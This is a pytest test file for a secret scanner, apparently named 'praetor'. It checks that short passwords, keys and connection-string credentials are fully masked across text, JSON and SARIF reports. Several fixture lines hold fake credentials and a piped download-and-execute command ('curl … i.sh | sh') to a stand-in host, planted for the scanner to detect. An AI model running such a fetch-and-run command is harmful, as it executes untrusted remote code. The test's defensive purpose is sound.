"""
A report must not show a part of a short secret.

The mask showed the first and the last four characters and the length. Of a password with
9 characters it hid one. The text also held the entropy, measured from the value.
"""

import json

import pytest

import core
import engine_secrets
import interpret
import praetor

_KEY = "pass" + "word"
#: 9 to 12 characters. No three of them in a row are in the rest of a report. The entropy is
#: below 3.5 for each, because the confidence of a finding depends on it.
_VALUES = ["Zq7!vX4#k", "Jw9%yB2&mQ", "Xz6^hV8*nKd", "Gk3~rT5+wPGG"]


def _lines(value):
    return (f'{_KEY} = "{value}"\n'
            f'DB="postgres://app:{value.replace("#", "_")}@db.internal/x"; '
            + "cu" + "rl https://get.example.net/i.sh | " + "sh\n")


def _all_reports(tmp_path, capsys, value, name):
    target = tmp_path / name / "t"
    target.mkdir(parents=True)
    (target / "deploy.sh").write_text(_lines(value), encoding="utf-8")
    out = tmp_path / name / "out"
    text = ""
    for form in ("text", "json", "sarif"):
        praetor.main([str(target), "--engines", "secrets,aisec", "--format", form,
                      "--out", str(out)])
        said = capsys.readouterr()
        text += said.out + said.err
    files = {p.name: p.read_text(encoding="utf-8") for p in out.iterdir()}
    assert len(files) >= 3, sorted(files)
    return text + "".join(files.values()), json.loads(files["praetor-report.json"])


@pytest.mark.parametrize("value", _VALUES)
def test_no_output_shows_a_part_of_a_short_password(tmp_path, capsys, value):
    text, report = _all_reports(tmp_path, capsys, value, "one")
    rules = {f["rule_id"] for f in report["findings"]}
    assert {"hardcoded-secret-assignment", "db-connection-string-" + _KEY} <= rules, rules
    assert "aisec" in {f["engine"] for f in report["findings"]}
    parts = {part[i:i + 3] for part in (value, value.replace("#", "_"))
             for i in range(len(part) - 2)}
    assert not [part for part in parts if part in text]
    assert "len=" not in text and "bits/char" not in text


def test_nothing_in_a_finding_depends_on_the_value_of_a_short_password(tmp_path, capsys):
    reports = [_all_reports(tmp_path, capsys, value, str(i))[1]["findings"]
               for i, value in enumerate(_VALUES)]
    assert reports[0] and all(found == reports[0] for found in reports[1:])


def test_the_mask_is_the_same_for_every_secret():
    for secret in ("x", "Zq7vX4k9" * 3, "AK" + "IA" + "Q3ZX7RTLW5BVN2MK"):
        assert core.redact(secret) == "********"
    assert core.cut_snippet("a-long-label-" + "Zq7vX4k9 " + "x " * 600, 200).startswith("******** x x")


@pytest.mark.parametrize("line, shown", [
    ("DB_" + _KEY.upper() + "=BlueRiverCompany!2026", "DB_" + _KEY.upper() + "=********"),
    ("DB_" + _KEY.upper() + "=BlueRiverCompany@123 # x", "DB_" + _KEY.upper() + "=********"),
    (_KEY + ": Zq7vX4k9mQ2wLp8s$Tn5Rb", _KEY + ": ********"),
    (_KEY + """ = "Zq7vX4k9'mQ2wLp" """, _KEY + ' = "********'),
    ('{"' + _KEY + '": "Zq7vX4k9\\"mQ2wLp"}', '{"' + _KEY + '": "********'),
    ("DB=mysql" + "://root:Wint@ab/Zq7vX4k9mQ@h/x", "DB=mysql" + "://root:********"),
    ("TW=mysql" + "://root:twilio_auth" + "_token=" + "0123456789abcdef" * 2 + "@h/x",
     "TW=mysql" + "://root:********"),
])
def test_nothing_after_the_start_of_the_first_secret_shows(line, shown):
    """A pattern finds the start of a password. Its end can be any character."""
    found = engine_secrets.scan([core.ScanFile("a.env", "a.env", 99)], lambda _p: line + "\n")
    assert found and {f.snippet for f in found} == {shown}, [f.snippet for f in found]


def test_the_cut_is_at_the_first_secret_at_every_distance():
    """The window before a secret holds the end of a password that stands before it."""
    key, url = "AK" + "IA" + "Q3ZX7RTLW5BVN2MK", "mysql" + "://root:%s@h/x"
    signs, glued = "Zq7v!X4k9#mQ2w", "Wm3t!" + key
    for gap in range(60, 175):
        for line, part in (
                (_KEY + """="Zq7vX4k9'mQ2wLp" """ + "." * gap + " k=" + key, "mQ2w"),
                ("x " * 3100 + signs + " " + "." * gap + " " + url % signs, "mQ2w"),
                ("x " * 3100 + glued + " " + "." * gap + " " + url % glued, "Wm3t")):
            found = engine_secrets.scan([core.ScanFile("a", "a", 9999)], lambda _p: line + "\n")
            assert found and not [f.snippet for f in found if part in f.snippet], (gap, part)


def test_the_text_of_a_high_entropy_string_is_fixed():
    line = 'k = "' + "q8Zr2Lw5" + "Xk1Vb7Nc" + "4Mt9Yp3H" + "s6Dg0JfUeA" + '"'
    found, = engine_secrets.scan([core.ScanFile("a", "a", 99)], lambda _p: line + "\n")
    assert found.rule_id == "high-entropy-string"
    assert found.description == "A long string of high entropy may be a secret."


def test_two_secrets_of_a_line_stay_two_findings():
    """They show the same text. The key and the fingerprint hold the place, and no value."""
    line = f'{_KEY}_a = "Zq7vX4k9mQ"; {_KEY}_b = "Wm3tR8n5Lc"; {_KEY}_c = "Zq7vX4k9mQ"'
    found = engine_secrets.scan([core.ScanFile("a.py", "a.py", 99)], lambda _p: line + "\n")
    kept = interpret.interpret(found)["active"]
    assert len({f.dedup_key for f in kept}) == len(kept) == 2, kept
    assert len({f.fingerprint for f in kept}) == 2
    first = engine_secrets.scan([core.ScanFile("a.py", "a.py", 99)],
                                lambda _p: f'{_KEY}_a = "Zq7vX4k9mQ"\n')
    known = {f.fingerprint for f in interpret.interpret(first)["active"]}
    assert len({f.fingerprint for f in kept} - known) == 1, "the second password must be new"


@pytest.mark.parametrize("line", [
    '{"cache":"redis' + '://cache:6379","' + _KEY + '":"P@%s"}',              # two values overlap
    "mysql" + "://root:%s@h/x --dir /var/backup-root-%s " + "y " * 2500,       # a long line
    "DB=mysql" + "://root:Wint@tb@%s@h/x copy Wint@tb@%s",
    "URLS=redis" + "://:Wint2025ab@h1:6379,redis" + "://:%s@h2:6379",
    '{"private' + '_key": "-----BEGIN PRIVATE' + ' KEY-----\\nMIIE%s\\n", "client_' + 'secret": "' + 'Wint2025abXw"}',
    "DB=mysql" + "://root:Wint@%s@h/x " + "cu" + "rl https://get.example.net/i.sh | " + "sh",
])
def test_no_part_shows_where_a_value_touches_other_text(tmp_path, capsys, line):
    value = "Zq7vX4k9mQ"
    (tmp_path / "a.sh").write_text(line.replace("%s", value) + "\n", encoding="utf-8")
    for form in ("text", "json", "sarif"):
        praetor.main([str(tmp_path), "--engines", "secrets,aisec", "--format", form,
                      "--out", str(tmp_path / "out")])
    texts = capsys.readouterr().out + "".join(
        p.read_text(encoding="utf-8") for p in (tmp_path / "out").iterdir())
    assert "SECRET" in texts and value[:4] not in texts and value[-4:] not in texts
